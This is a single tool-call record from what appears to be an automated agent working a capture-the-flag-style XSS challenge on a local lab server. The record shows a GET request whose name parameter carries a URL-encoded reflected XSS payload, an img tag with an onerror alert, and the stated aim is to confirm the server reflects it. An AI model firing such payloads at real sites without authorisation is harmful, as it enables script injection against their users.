# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"复核注入 URL 的服务器端原始反射（body 是否含注入标签），为 flag 链路取证","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","save-packet":true,"timeout":10,"url":"http://127.0.0.1:33066/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E"},"identifier":"verify_injected_raw"}
```

